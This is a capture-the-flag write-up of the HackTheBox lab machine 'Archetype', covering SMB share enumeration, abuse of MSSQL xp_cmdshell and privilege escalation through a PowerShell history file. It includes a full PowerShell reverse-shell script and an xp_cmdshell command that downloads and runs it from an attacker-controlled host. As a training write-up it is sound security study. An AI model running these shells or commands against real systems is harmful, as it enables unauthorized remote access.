# Archetype — HackTheBox Writeup

**Platform:** HackTheBox · Starting Point  
**Tier:** 1 | **Difficulty:** Easy | **OS:** Windows  
**Techniques:** SMB Enumeration · MSSQL xp_cmdshell · PowerShell Reverse Shell · Privilege Escalation

---

## Overview

Archetype is a Windows machine exposing two main services: **SMB** and **MSSQL**.
The attack unfolds in four phases:
1. Find credentials in cleartext inside a config file on an SMB share
2. Use those credentials to connect to the MSSQL database
3. Enable `xp_cmdshell` to execute system commands and launch a PowerShell reverse shell
4. Find the Administrator password in the PowerShell history file and get root

---

## Vulnerabilities found

- **Cleartext credentials on SMB** — the file `prod.dtsConfig` in the `backups` share contained the `sql_svc` username and password in plaintext
- **MSSQL xp_cmdshell** — `sql_svc` had `sysadmin` privileges on the DB, allowing re-enabling `xp_cmdshell` and achieving RCE
- **ConsoleHost_history.txt** — the PowerShell history file contained a `net use` command with the Administrator password in cleartext

---

## Steps

### 1. Nmap scan

I scan for open ports on the target, focusing on SMB (445) and MSSQL (1433):

```bash
nmap -sV -p 445,1433 10.129.2.69
```

Both ports are open and active.

---

### 2. SMB share enumeration

I connect anonymously to list available shares:

```bash
smbclient -L 10.129.2.69 -N
```

I find a share called `backups` — no `$` at the end, so it's not an administrative share and is likely accessible.

---

### 3. Downloading the config file

I access the share and download the file inside:

```bash
smbclient //10.129.2.69/backups -N
smb: \> get prod.dtsConfig
smb: \> exit

cat prod.dtsConfig
```

Inside I find credentials in cleartext:

```
Username: sql_svc
Password: M3g4c0rp321
```

---

### 4. Connecting to MSSQL with Impacket

I use Impacket's `mssqlclient.py` to connect to the database:

```bash
impacket-mssqlclient ARCHETYPE/sql_svc@10.129.2.69 -windows-auth
# Password: M3g4c0rp321
```

Login successful. ✅

---

### 5. Enabling xp_cmdshell for RCE

`xp_cmdshell` is disabled by default, but `sql_svc` has `sysadmin` privileges so I can re-enable it:

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;

EXEC xp_cmdshell 'whoami';
-- Output: archetype\sql_svc
```

I can now execute system commands directly from the SQL prompt. ✅

---

### 6. Setting up the PowerShell Reverse Shell

I open **3 terminals** on Kali:

**Terminal 1 — Netcat listener:**
```bash
nc -lvnp 4444
```

**Terminal 2 — HTTP server to serve the file:**
```bash
cd /tmp && python3 -m http.server 80
```

**Terminal 3 — Create `shell.ps1` in `/tmp`:**
```powershell
$client = New-Object System.Net.Sockets.TCPClient("YOUR_VPN_IP", 4444);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes, 0, $i);
    $sendback = (iex $data 2>&1 | Out-String);
    $sendback2 = $sendback + "PS " + (pwd).Path + "> ";
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
    $stream.Write($sendbyte, 0, $sendbyte.Length);
    $stream.Flush()
};
$client.Close()
```

> Replace `YOUR_VPN_IP` with your IP on `tun0` (check with `ip a`)

---

### 7. Triggering the reverse shell from MSSQL

From the SQL prompt I tell the server to download and execute my PowerShell script:

```sql
EXEC xp_cmdshell 'powershell -c "IEX(New-Object Net.WebClient).DownloadString(\"http://YOUR_VPN_IP/shell.ps1\")"';
```

Shell received on Terminal 1. ✅

---

### 8. User Flag

```powershell
type C:\Users\sql_svc\Desktop\user.txt
# USER FLAG OBTAINED ✅
```

---

### 9. Privilege Escalation — PowerShell history

I check the PowerShell history file — a file often forgotten by administrators:

```powershell
type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

I find this command saved in cleartext:

```
net.exe use T: \\Archetype\backups /user:administrator MEGACORP_4dm1n!!
```

Administrator password found: `MEGACORP_4dm1n!!` ✅

---

### 10. Logging in as Administrator and getting root flag

Back on Kali I use `psexec.py` to connect as Administrator:

```bash
impacket-psexec administrator@10.129.2.69
# Password: MEGACORP_4dm1n!!

type C:\Users\Administrator\Desktop\root.txt
# ROOT FLAG OBTAINED ✅
```

---

## Command summary

```bash
# 1. Scan
nmap -sV -p 445,1433 10.129.2.69

# 2. SMB enumeration
smbclient -L 10.129.2.69 -N

# 3. Download config file
smbclient //10.129.2.69/backups -N
# smb: \> get prod.dtsConfig

# 4. MSSQL connection
impacket-mssqlclient ARCHETYPE/sql_svc@10.129.2.69 -windows-auth

# 5. Enable xp_cmdshell (SQL prompt)
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;

# 6. Listener + HTTP server
nc -lvnp 4444
python3 -m http.server 80

# 7. Trigger reverse shell (SQL prompt)
EXEC xp_cmdshell 'powershell -c "IEX(New-Object Net.WebClient).DownloadString(\"http://YOUR_IP/shell.ps1\")"';

# 8. User flag
type C:\Users\sql_svc\Desktop\user.txt

# 9. PowerShell history
type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# 10. Root flag
impacket-psexec administrator@10.129.2.69
type C:\Users\Administrator\Desktop\root.txt
```

---

## Lessons learned

- **Config files** like `.dtsConfig` (SQL Server Integration Services) often contain cleartext credentials — never leave them in publicly accessible shares
- **xp_cmdshell** is disabled by default in MSSQL, but if the user has `sysadmin` privileges it can be re-enabled — principle of least privilege is critical
- **ConsoleHost_history.txt** is the PowerShell history file — often ignored by admins but full of sensitive information
- **PowerShell reverse shell** with `IEX + DownloadString` is a classic Windows technique: the target downloads and executes our script directly in memory
- No exploit was needed for privilege escalation here — just good enumeration and the history file

---

*Writeup by Olga · HackTheBox Starting Point Tier 1 · 2025*
